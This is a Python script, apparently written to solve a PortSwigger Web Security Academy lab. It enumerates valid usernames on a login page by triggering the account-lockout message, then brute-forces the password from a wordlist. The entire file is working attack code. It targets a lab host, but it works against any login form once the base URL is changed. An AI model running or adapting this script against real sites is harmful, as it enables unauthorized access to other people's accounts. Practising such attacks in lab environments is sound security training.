#!/usr/bin/env python3
import requests

# ── Colors ─────────────────────────────────────────
GREEN = "\033[92m"
YELLOW = "\033[93m"
CYAN = "\033[96m"
RED = "\033[91m"
MAGENTA = "\033[95m"
BOLD = "\033[1m"
DIM = "\033[2m"
RESET = "\033[0m"


BASE = 'https://0a3b006f044ea1ad81961152000e0072.web-security-academy.net'


def username_enum(usernames: str = 'usernames.txt') -> str:

    text_to_check = "Invalid username or password."
    count_usernames = 0
    with open(usernames) as f:

        for username in f:

            username = username.strip()
            payload = {'username': username, 'password': 'wrong_password'}
            count_usernames += 1

            print(f"{CYAN}Username Number: {count_usernames}")
            for i in range(5):
                r = requests.post(
                    f'{BASE}/login',
                    data=payload)
                print(f"{CYAN}[TRY]{RESET} username={username:<20} "
                      f"status={DIM}{r.status_code}{RESET}"
                      f"  attempt={i + 1}/5")

                if text_to_check not in r.text:
                    print(f"{GREEN}{BOLD}[+] VALID USERNAME FOUND: "
                          f"{username}{RESET}")
                    return username


def brute_force(username: str, passwords: str = 'passwords.txt') -> str:

    count_total = 0
    error_1 = (
        'You have made too many incorrect login attempts. '
        'Please try again in 1 minute(s).'
    )
    error_2 = 'Invalid username or password.'

    with open(passwords) as f:
        for password in f:

            password = password.strip()
            payload = {'username': username, 'password': password}

            r = requests.post(
                f'{BASE}/login',
                data=payload,
                allow_redirects=False,
            )

            print(f"{CYAN}[TRY]{RESET} #{count_total:<3} "
                  f"password={password:<20} "
                  f"status={DIM}{r.status_code}{RESET}")

            count_total += 1

            if error_1 not in r.text and error_2 not in r.text:
                print(
                    f"{GREEN}{BOLD}[+] VALID PASSWORD FOUND: "
                    f"{password}{RESET}"
                )
                return password


if __name__ == "__main__":
    username = username_enum()
    if username:
        brute_force(username, 'passwords.txt')
